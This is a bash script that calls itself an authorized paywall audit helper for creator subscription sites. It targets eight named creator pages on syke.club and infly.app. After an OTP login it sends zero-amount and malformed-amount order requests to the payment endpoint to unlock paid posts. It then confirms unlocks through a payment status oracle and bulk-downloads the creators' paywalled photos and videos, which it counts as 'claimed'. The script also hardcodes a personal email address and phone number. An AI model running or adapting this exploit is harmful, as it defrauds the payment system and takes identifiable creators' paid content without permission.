#!/usr/bin/env bash
# Authorized dummy-site paywall audit helper: discover, unlock, and download
# affected posts across Subhashree / MK / Rashmi Syke-platform sites.
set -uo pipefail

EMAIL="vishuingole3@gmail.com"
MOBILE="7219894828"
CTRYCODE="91"
UA="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
PAY_ORACLE="https://renownapp.com/order/payment"
KNOWN_FANID="998201344557599695"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORK_DIR="${SYKE_AUDIT_DIR:-/tmp/syke_audit}"
STATE_DIR="$WORK_DIR/state"
OUT_DIR="${SYKE_OUT_DIR:-$SCRIPT_DIR}"
FANID_FILE="$STATE_DIR/fanid"

SITES=(
  "subhashree|https://againsubha.infly.app|againsubha"
  "mk|https://mekajalpandey.syke.club|mekajalpandey"
  "rashmi|https://syke.club/resmi_nair|resmi_nair"
  "rupsa|https://rupsasaha20.syke.club/|rupsasaha20"
  "nehal|https://nehalvadoliya.syke.club/|nehalvadoliya"
  "tanya|https://tanyaarora.syke.club/|tanyaarora"
  "hiral|https://Radadiya93.syke.club/|Radadiya93"
  "alina|https://dilsealina.syke.club/|dilsealina"
)

SITE_FILTER=""
MODE="run"
NO_DOWNLOAD=0
VERIFY_OTP=""

log()  { printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }
warn() { printf '[%s] ! %s\n' "$(date +%H:%M:%S)" "$*" >&2; }

parse_site() {
  local line="$1" rest
  S_KEY="${line%%|*}"
  rest="${line#*|}"
  S_ARTIST="${rest##*|}"
  S_HOME="${rest%|*}"
  S_ORIGIN="$(printf '%s' "$S_HOME" | sed -E 's#(https?://[^/]+).*#\1#')"
  S_JAR="$STATE_DIR/$S_KEY.cookies"
  S_OUT="$OUT_DIR/$S_KEY"
  S_IDS="$STATE_DIR/$S_KEY.ids.tsv"
  S_HOME_HTML="$STATE_DIR/$S_KEY.home.html"
  S_RUN="$STATE_DIR/$S_KEY.run.tsv"
  S_VERIFIED="$STATE_DIR/$S_KEY.verified"
}

seed_jar() {
  curl -s -A "$UA" -c "$S_JAR" "$S_HOME" -o /dev/null
}

post_form() {
  local url="$1"; shift
  curl -s -A "$UA" -b "$S_JAR" \
    -H "X-Requested-With: XMLHttpRequest" \
    -H "Referer: $S_REFERER" \
    -H "Origin: $S_ORIGIN" \
    -H "Content-Type: application/x-www-form-urlencoded; charset=UTF-8" \
    -X POST "$url" "$@"
}

trigger_otp() {
  local resp
  S_REFERER="$S_HOME"
  seed_jar
  resp="$(post_form -c "$S_JAR" "$S_ORIGIN/fan-login" \
    --data-urlencode "email=$EMAIL" \
    --data-urlencode "mobile=$MOBILE")"
  if printf '%s' "$resp" | jq -e '.message=="OTP sent"' >/dev/null 2>&1; then
    log "[$S_KEY] OTP sent to $EMAIL / ...${MOBILE: -4} ($S_ORIGIN)"
    rm -f "$S_VERIFIED"
    return 0
  fi
  warn "[$S_KEY] OTP trigger failed: $resp"
  return 1
}

verify_otp() {
  local otp="$1" resp
  [ -n "$otp" ] || return 1
  S_REFERER="$S_HOME"
  resp="$(post_form -c "$S_JAR" "$S_ORIGIN/fan/verify-otp" \
    --data-urlencode "email=$EMAIL" \
    --data-urlencode "mobile=$MOBILE" \
    --data-urlencode "otp=$otp")"
  if printf '%s' "$resp" | jq -e '.message=="Verification Successfully done"' >/dev/null 2>&1; then
    touch "$S_VERIFIED"
    log "[$S_KEY] OTP verified"
    return 0
  fi
  warn "[$S_KEY] OTP verification failed: $resp"
  return 1
}

discover() {
  local tier tid tiers fallback="$STATE_DIR/$S_KEY.posts.html"
  S_REFERER="$S_HOME"
  curl -s -A "$UA" -b "$S_JAR" "$S_HOME" -o "$S_HOME_HTML"
  if [ "$(wc -c < "$S_HOME_HTML" | tr -d ' ')" -lt 10000 ]; then
    curl -s -A "$UA" -b "$S_JAR" "$S_ORIGIN/posts/$S_ARTIST" -o "$fallback"
    cat "$fallback" >> "$S_HOME_HTML"
  fi
  : > "$S_IDS"

  grep -oE "showpaymentmodal2\('post','[0-9]{18}','[0-9]+'" "$S_HOME_HTML" \
    | sed -E "s/.*'([0-9]{18})','([0-9]+)'/\1\t\2\tstandalone/" >> "$S_IDS"

  grep -oE "data-pid=\"[0-9]{18}\"|/post/blur/[0-9]{18}" "$S_HOME_HTML" \
    | grep -oE "[0-9]{18}" \
    | awk '{print $1 "\t0\tpost"}' >> "$S_IDS"

  tiers="$(grep -oE "/tier/posts\?tier=[0-9]{18}" "$S_HOME_HTML" | grep -oE "[0-9]{18}" | sort -u)"
  for tid in $tiers; do
    tier="$STATE_DIR/$S_KEY.tier.$tid.html"
    curl -s -A "$UA" -b "$S_JAR" "$S_ORIGIN/tier/posts?tier=$tid" -o "$tier"
    grep -oE "commentscount-[0-9]{18}" "$tier" \
      | sed -E "s/commentscount-([0-9]{18})/\1\t0\ttier:$tid/" >> "$S_IDS"
  done

  awk -F'\t' '!seen[$1]++' "$S_IDS" > "$S_IDS.tmp" && mv "$S_IDS.tmp" "$S_IDS"
  log "[$S_KEY] discovered $(wc -l < "$S_IDS" | tr -d ' ') post IDs"
}

resolve_fanid() {
  local home_fan="$STATE_DIR/$S_KEY.auth.html" fid
  curl -s -A "$UA" -b "$S_JAR" "$S_HOME" -o "$home_fan"
  fid="$(grep -oE "/chat/[0-9]{18}-[0-9]{18}" "$home_fan" | head -1 | grep -oE "[0-9]{18}$")"
  if [ -n "$fid" ]; then
    FANID="$fid"
    echo "$fid" > "$FANID_FILE"
  elif [ -f "$FANID_FILE" ]; then
    FANID="$(cat "$FANID_FILE")"
  else
    FANID="$KNOWN_FANID"
  fi
  log "[$S_KEY] fanid=$FANID"
}

local_file() {
  local f
  for f in "$S_OUT/$1".* "$S_OUT/$1"_*; do
    [ -f "$f" ] && return 0
  done
  return 1
}

is_unlocked() {
  local pid="$1" detail
  detail="$(curl -s -A "$UA" -b "$S_JAR" \
    -H "X-Requested-With: XMLHttpRequest" -H "Referer: $S_REFERER" \
    "$S_ORIGIN/post/get-details?fanid=$FANID&postid=$pid")"
  printf '%s' "$detail" | jq -e '.post.unlocked==1' >/dev/null 2>&1
}

is_publicly_served() {
  local pid="$1" code ctype redir
  read -r code ctype redir <<< "$(curl -s -A "$UA" -b "$S_JAR" -H "Referer: $S_REFERER" -o /dev/null -w '%{http_code} %{content_type} %{redirect_url}' "$S_ORIGIN/post/serve/$pid?resolution=high")"
  [[ "$code" == "200" && "$ctype" == image/* ]] && return 0
  [[ "$code" == "200" && "$ctype" == video/* ]] && return 0
  [[ "$code" == "302" && "$redir" == *"storage.googleapis.com"* ]] && return 0
  return 1
}

pay_status() {
  local oid="$1" body
  [ -n "$oid" ] || { echo "none"; return; }
  body="$(curl -s "$PAY_ORACLE?orderid=$oid")"
  case "$body" in
    *"Payment already done"*) echo "paid" ;;
    *"checkout.stripe.com"*|*"Redirecting"*) echo "stripe" ;;
    *) echo "unknown" ;;
  esac
}

unlock_post() {
  local pid="$1" resp oid st extra artist_arg
  local variants=(
    "type=post&amount=0"
    "type=post&amount=0&src=dmunlock"
    "type=post&amount=0&onlywallet=1&price=0"
    "type=post&amount=0e1"
    "type=post&amount=0&comboid=combo0"
  )
  if [ "$NO_DOWNLOAD" -eq 1 ]; then
    variants=("type=post&amount=0")
  fi
  for artist_arg in "with" "without"; do
    for extra in "${variants[@]}"; do
      local args=(
        --data-urlencode "name=Audit"
        --data-urlencode "email=$EMAIL"
        --data-urlencode "mobile=$MOBILE"
        --data-urlencode "entityid=$pid"
        --data-urlencode "comboid="
        --data-urlencode "ask="
        --data-urlencode "servicetitle=audit"
        --data-urlencode "ctrycode=$CTRYCODE"
        --data-urlencode "instaname="
        --data-urlencode "sdatetime="
        --data "$extra"
      )
      [ "$artist_arg" = "with" ] && args+=(--data-urlencode "artist=$S_ARTIST")
      resp="$(post_form "$S_ORIGIN/videoasks/new" "${args[@]}")"
      if [[ "$resp" == *"already unlocked this content"* ]]; then
        echo "already"; return 0
      fi
      oid="$(printf '%s' "$resp" | jq -r '.orderid // empty' 2>/dev/null)"
      if [ -n "$oid" ]; then
        st="$(pay_status "$oid")"
        case "$st" in
          paid)    echo "unlocked"; return 0 ;;
          stripe)  echo "protected"; return 0 ;;
        esac
      fi
    done
  done
  echo "failed"
}

create_order() {
  local pid="$1" resp
  resp="$(post_form "$S_ORIGIN/videoasks/new" \
    --data-urlencode "name=Audit" \
    --data-urlencode "email=$EMAIL" \
    --data-urlencode "mobile=$MOBILE" \
    --data-urlencode "artist=$S_ARTIST" \
    --data-urlencode "type=post" \
    --data-urlencode "entityid=$pid" \
    --data-urlencode "amount=0" \
    --data-urlencode "comboid=" \
    --data-urlencode "ask=" \
    --data-urlencode "servicetitle=audit" \
    --data-urlencode "ctrycode=$CTRYCODE" \
    --data-urlencode "instaname=" \
    --data-urlencode "sdatetime=")"
  [[ "$resp" == *"already unlocked this content"* ]] && { echo "already"; return; }
  printf '%s' "$resp" | jq -r '.orderid // empty' 2>/dev/null
}

download_media() {
  local pid="$1" idx="$2" total="$3" url="$4" tmp="$STATE_DIR/dl.$pid.$idx" ct size ext dest magic
  rm -f "$tmp"
  ct="$(curl -s -L -A "$UA" -b "$S_JAR" -H "Referer: $S_REFERER" \
    -o "$tmp" -w '%{content_type}' "$url")"
  size="$(wc -c < "$tmp" | tr -d ' ')"
  [ "$size" -gt 0 ] || { warn "[$S_KEY] $pid[$idx] empty response"; rm -f "$tmp"; return 1; }
  magic="$(head -c 12 "$tmp" | xxd -p 2>/dev/null)"
  case "$ct" in
    *jpeg*|*jpg*) ext=jpg ;;
    *png*)        ext=png ;;
    *gif*)        ext=gif ;;
    *webp*)       ext=webp ;;
    *mp4*)        ext=mp4 ;;
    *quicktime*)  ext=mov ;;
    *webm*)       ext=webm ;;
    *)
      case "$magic" in
        ffd8ff*)      ext=jpg ;;
        89504e47*)    ext=png ;;
        47494638*)    ext=gif ;;
        52494646*57454250) ext=webp ;;
        *66747970*)   ext=mp4 ;;
        *)            ext=bin ;;
      esac
      ;;
  esac
  if [ "$total" -gt 1 ]; then
    dest="$S_OUT/${pid}_${idx}.${ext}"
  else
    dest="$S_OUT/$pid.$ext"
  fi
  mv "$tmp" "$dest"
  printf '%s\t%s\t%s\t%s\t%s\n' "$pid" "$idx" "$ct" "$size" "$(shasum -a 256 "$dest" | awk '{print $1}')" >> "$S_OUT/manifest.tsv"
  DL_NAMES="${DL_NAMES:+${DL_NAMES}, }$(basename "$dest")"
  DL_COUNT=$((DL_COUNT + 1))
}

download_post() {
  local pid="$1" html src_list src idx count url
  DL_COUNT=0
  DL_NAMES=""
  [ -f "$S_OUT/manifest.tsv" ] || printf 'postid\tindex\tcontent_type\tbytes\tsha256\n' > "$S_OUT/manifest.tsv"

  html="$(curl -s -A "$UA" -b "$S_JAR" \
    -H "X-Requested-With: XMLHttpRequest" -H "Referer: $S_REFERER" \
    "$S_ORIGIN/post/serve/$pid?responsetype=html")"
  src_list="$(printf '%s' "$html" | grep -oE "src=['\"][^'\"]*(serve|storage\.googleapis)[^'\"]*['\"]" \
    | sed -E "s/^src=['\"]//;s/['\"]$//" | sort -u)"
  [ -n "$src_list" ] || src_list="/post/serve/$pid?resolution=high"
  count="$(printf '%s\n' "$src_list" | wc -l | tr -d ' ')"

  idx=0
  while IFS= read -r src; do
    [ -n "$src" ] || continue
    case "$src" in
      /*) url="$S_ORIGIN$src" ;;
      *)  url="$src" ;;
    esac
    download_media "$pid" "$idx" "$count" "$url" || true
    idx=$((idx + 1))
  done <<< "$src_list"

  [ "$DL_COUNT" -gt 0 ]
}

crawl_site() {
  local pid price kind verdict file oid prev="$STATE_DIR/$S_KEY.prev.tsv"
  S_REFERER="$S_HOME"
  [ "$NO_DOWNLOAD" -eq 1 ] || mkdir -p "$S_OUT"
  [ -f "$S_RUN" ] && cp "$S_RUN" "$prev" || : > "$prev"
  : > "$S_RUN"
  resolve_fanid

  local skipped=0 claimed=0 protected=0 failed=0 accessible=0
  while IFS=$'\t' read -r pid price kind; do
    [ -n "$pid" ] || continue
    if [ "$NO_DOWNLOAD" -eq 1 ] && grep -qF "$pid	accessible	" "$prev"; then
      accessible=$((accessible + 1))
      printf '%s\taccessible\tunlocked\n' "$pid" >> "$S_RUN"
      continue
    fi
    if [ "$NO_DOWNLOAD" -eq 0 ] && local_file "$pid"; then
      skipped=$((skipped + 1))
      printf '%s\tskipped\t%s\n' "$pid" "$(ls "$S_OUT/$pid".* 2>/dev/null | head -1)" >> "$S_RUN"
      continue
    fi
    verdict="protected"
    if is_unlocked "$pid"; then
      verdict="unlocked"
    elif [ "$NO_DOWNLOAD" -eq 1 ] && grep -qF "$pid	accessible	" "$S_RUN"; then
      verdict="already_accessible"
    else
      oid="$(create_order "$pid")"
      if [ -n "$oid" ]; then
        case "$(pay_status "$oid")" in
          paid) verdict="unlocked" ;;
          stripe) verdict="protected" ;;
          *) verdict="failed" ;;
        esac
      fi
      if [[ "$verdict" == "protected" || "$verdict" == "failed" ]] && is_publicly_served "$pid"; then
        verdict="public"
      fi
    fi
    case "$verdict" in
      already|unlocked|public|already_accessible)
        if [ "$NO_DOWNLOAD" -eq 1 ]; then
          accessible=$((accessible + 1))
          printf '%s\taccessible\t%s\n' "$pid" "$verdict" >> "$S_RUN"
          log "[$S_KEY] ACCESSIBLE $pid"
          continue
        fi
        if download_post "$pid"; then
          claimed=$((claimed + DL_COUNT))
          printf '%s\tclaimed\t%s\n' "$pid" "$DL_NAMES" >> "$S_RUN"
          log "[$S_KEY] NEW $pid ($DL_COUNT file(s)) -> $DL_NAMES"
        else
          failed=$((failed + 1))
          printf '%s\tfailed\tdownload\n' "$pid" >> "$S_RUN"
        fi
        ;;
      protected)
        protected=$((protected + 1))
        printf '%s\tprotected\t%s\n' "$pid" "$price" >> "$S_RUN"
        ;;
      *)
        failed=$((failed + 1))
        printf '%s\tfailed\tunlock\n' "$pid" >> "$S_RUN"
        ;;
    esac
  done < "$S_IDS"
  log "[$S_KEY] discovered=$(wc -l < "$S_IDS" | tr -d ' ') skipped=$skipped $([ "$NO_DOWNLOAD" -eq 1 ] && echo "accessible=$accessible" || echo "NEW=$claimed") protected=$protected failed=$failed"
}

crawl_all() {
  local line
  for line in "${SITES[@]}"; do
    [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "${line%%|*}" ] || continue
    parse_site "$line"
    [ -f "$S_VERIFIED" ] || { warn "[$S_KEY] no verified session, run trigger/verify first"; continue; }
    discover
    crawl_site
  done
  print_summary
}

print_summary() {
  echo
  echo "==================== SUMMARY ===================="
  local line key new_count acc_count
  local total_new=0 total_acc=0
  for line in "${SITES[@]}"; do
    key="${line%%|*}"
    [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "$key" ] || continue
    parse_site "$line"
    [ -f "$S_RUN" ] || continue
    new_count="$(awk -F'\t' '$2=="claimed"{n+=split($3,a,", ")} END{print n+0}' "$S_RUN")"
    acc_count="$(grep -c $'\taccessible\t' "$S_RUN")"
    total_new=$((total_new + new_count))
    total_acc=$((total_acc + acc_count))
    printf '%-12s discovered=%-4s skipped=%-4s %s=%-4s protected=%-4s failed=%-4s\n' \
      "$key" \
      "$(wc -l < "$S_IDS" | tr -d ' ')" \
      "$(grep -c $'\tskipped\t' "$S_RUN")" \
      "$([ "$NO_DOWNLOAD" -eq 1 ] && echo accessible || echo NEW)" \
      "$([ "$NO_DOWNLOAD" -eq 1 ] && echo "$acc_count" || echo "$new_count")" \
      "$(grep -c $'\tprotected\t' "$S_RUN")" \
      "$(grep -c $'\tfailed\t' "$S_RUN")"
    if [ "$NO_DOWNLOAD" -eq 1 ] && [ "$acc_count" -gt 0 ]; then
      echo "  Accessible posts ($key):"
      grep $'\taccessible\t' "$S_RUN" | awk -F'\t' '{print "    " $1}'
    elif [ "$new_count" -gt 0 ]; then
      echo "  Newly claimed files ($key):"
      grep $'\tclaimed\t' "$S_RUN" | awk -F'\t' '{print "    " $1 " -> " $3}'
    fi
  done
  if [ "$NO_DOWNLOAD" -eq 1 ]; then
    echo "TOTAL ACCESSIBLE POSTS: $total_acc"
  else
    echo "TOTAL NEW FILES CLAIMED: $total_new"
  fi
  echo "================================================="
}

run_one_site() {
  local line="$1" otp
  parse_site "$line"
  if [ -f "$S_VERIFIED" ]; then
    log "[$S_KEY] existing session verified"
  else
    if trigger_otp; then
      printf 'Enter OTP for %s (%s), or blank to skip: ' "$S_KEY" "$S_ORIGIN"
      read -r otp
      if [ -z "$otp" ]; then
        warn "[$S_KEY] skipped (no OTP entered)"
        return 1
      fi
      verify_otp "$otp" || return 1
    else
      return 1
    fi
  fi
  discover
  crawl_site
  local prev_filter="$SITE_FILTER"
  SITE_FILTER="$S_KEY"
  print_summary
  SITE_FILTER="$prev_filter"
}

usage() {
  cat <<'EOF'
Usage: audit_unlock.sh [run|trigger|verify <OTP>|crawl|discover] [--site <key>]

  run               Interactive menu: pick ONE profile, trigger OTP for that
                    profile only, enter OTP, then unlock + download (default)
  trigger           Trigger OTP for one site only (use with --site)
  verify <OTP>      Verify a previously triggered OTP (no re-trigger, no guessing)
  crawl             Crawl/unlock/download using existing verified sessions
  discover          List post IDs per site without unlocking

  --site <key>      Skip the menu and use one profile key (see menu for the full list)
  --no-download     Unlock/check only; do not download media files

Downloads go to the folder containing this script: <script dir>/<subhashree|mk|rashmi>/

Environment overrides:
  SYKE_AUDIT_DIR    state dir (default /tmp/syke_audit)
  SYKE_OUT_DIR      parent download dir (default: script folder)
EOF
}

while [ $# -gt 0 ]; do
  case "$1" in
    --site) SITE_FILTER="$2"; shift 2 ;;
    --no-download) NO_DOWNLOAD=1; shift ;;
    verify) MODE="$1"; shift; if [[ "${1:-}" =~ ^[0-9]{4,8}$ ]]; then VERIFY_OTP="$1"; shift; fi ;;
    run|trigger|crawl|discover) MODE="$1"; shift ;;
    -h|--help) usage; exit 0 ;;
    *) MODE="$1"; shift ;;
  esac
done

mkdir -p "$STATE_DIR" "$OUT_DIR"

case "$MODE" in
  trigger)
    if [ -z "$SITE_FILTER" ]; then
      warn "specify one site: ./audit_unlock.sh trigger --site <subhashree|mk|rashmi>"
      exit 1
    fi
    for line in "${SITES[@]}"; do
      [ "$SITE_FILTER" = "${line%%|*}" ] || continue
      parse_site "$line"
      trigger_otp
    done
    echo "Enter OTP when ready: ./audit_unlock.sh verify <OTP> --site $SITE_FILTER"
    ;;
  verify)
    OTP="$VERIFY_OTP"
    if [ -z "$OTP" ]; then usage; exit 1; fi
    for line in "${SITES[@]}"; do
      [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "${line%%|*}" ] || continue
      parse_site "$line"
      verify_otp "$OTP"
    done
    ;;
  discover)
    for line in "${SITES[@]}"; do
      [ -z "$SITE_FILTER" ] || [ "$SITE_FILTER" = "${line%%|*}" ] || continue
      parse_site "$line"
      seed_jar
      discover
    done
    ;;
  crawl)
    crawl_all
    ;;
  run)
    if [ -n "$SITE_FILTER" ]; then
      for line in "${SITES[@]}"; do
        [ "$SITE_FILTER" = "${line%%|*}" ] || continue
        run_one_site "$line"
      done
    else
      while true; do
        echo
        echo "Choose a profile to crawl:"
        i=1
        for line in "${SITES[@]}"; do
          parse_site "$line"
          printf '  %d) %-12s %s\n' "$i" "$S_KEY" "$S_HOME"
          i=$((i + 1))
        done
        printf '  q) quit\nSelection: '
        read -r choice
        case "$choice" in
          q|Q|"") exit 0 ;;
          [0-9]*)
            if [ "$choice" -ge 1 ] && [ "$choice" -le "${#SITES[@]}" ] 2>/dev/null; then
              run_one_site "${SITES[$((choice - 1))]}"
            else
              warn "invalid selection"
            fi
            ;;
          *) warn "invalid selection" ;;
        esac
        printf 'Crawl another profile? [y/N]: '
        read -r again
        case "$again" in y|Y) ;; *) exit 0 ;; esac
      done
    fi
    ;;
  *)
    usage
    exit 1
    ;;
esac
